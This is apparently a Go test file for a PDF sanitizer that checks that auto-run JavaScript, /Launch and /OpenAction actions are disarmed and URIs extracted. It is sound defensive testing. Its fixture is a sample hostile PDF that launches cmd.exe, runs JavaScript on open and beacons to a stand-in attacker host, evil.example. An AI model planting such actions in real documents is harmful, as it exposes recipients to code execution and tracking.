package cleandoc

import (
	"bytes"
	"testing"
)

func TestInspectAndDisarmPDFNeutralizesActiveThreatsAndPreservesLength(t *testing.T) {
	malicious := []byte(`%PDF-1.7
1 0 obj
<< /Type /Catalog /OpenAction 2 0 R >>
endobj
2 0 obj
<< /S /JavaScript /JS (app.alert('pwn')) /Next 3 0 R >>
endobj
3 0 obj
<< /S /Launch /F (cmd.exe) /URI (https://evil.example/beacon?id=42) /Extra /JSON >>
endobj
xref
0 4
%%EOF`)

	cleaned, rep, err := InspectAndDisarmPDF(malicious, PDFOptions{NeutralizeURIs: true})
	if err != nil {
		t.Fatalf("InspectAndDisarmPDF failed: %v", err)
	}
	if !rep.ValidPDF || rep.RiskLevel != "critical" {
		t.Fatalf("expected critical valid PDF report, got %+v", rep)
	}
	if !rep.CleanVerified {
		t.Fatal("expected CleanVerified=true after PDF disarm")
	}
	if len(cleaned) != len(malicious) {
		t.Fatalf("expected exact byte-length preservation (%d vs %d)", len(cleaned), len(malicious))
	}
	if bytes.Contains(cleaned, []byte("/JavaScript")) || bytes.Contains(cleaned, []byte("/OpenAction")) || bytes.Contains(cleaned, []byte("/Launch")) {
		t.Fatal("expected /JavaScript, /OpenAction, and /Launch to be disarmed")
	}
	if !bytes.Contains(cleaned, []byte("/JSON")) {
		t.Fatal("expected unrelated /JSON token not to be mangled by /JS rule")
	}
	if len(rep.ExtractedURIs) != 1 || rep.ExtractedURIs[0] != "https://evil.example/beacon?id=42" {
		t.Fatalf("unexpected ExtractedURIs: %+v", rep.ExtractedURIs)
	}
}

func TestInspectCleanPDFReportsClean(t *testing.T) {
	clean := []byte("%PDF-1.4\n1 0 obj << /Type /Catalog >> endobj\n%%EOF")
	_, rep, err := InspectAndDisarmPDF(clean, PDFOptions{NeutralizeURIs: false})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if rep.RiskLevel != "clean" || len(rep.Findings) != 0 || !rep.CleanVerified {
		t.Fatalf("expected clean report, got %+v", rep)
	}
}

func TestInspectInvalidPDFErrors(t *testing.T) {
	if _, _, err := InspectAndDisarmPDF([]byte("not a pdf"), PDFOptions{}); err == nil {
		t.Fatal("expected error for non-PDF input")
	}
}
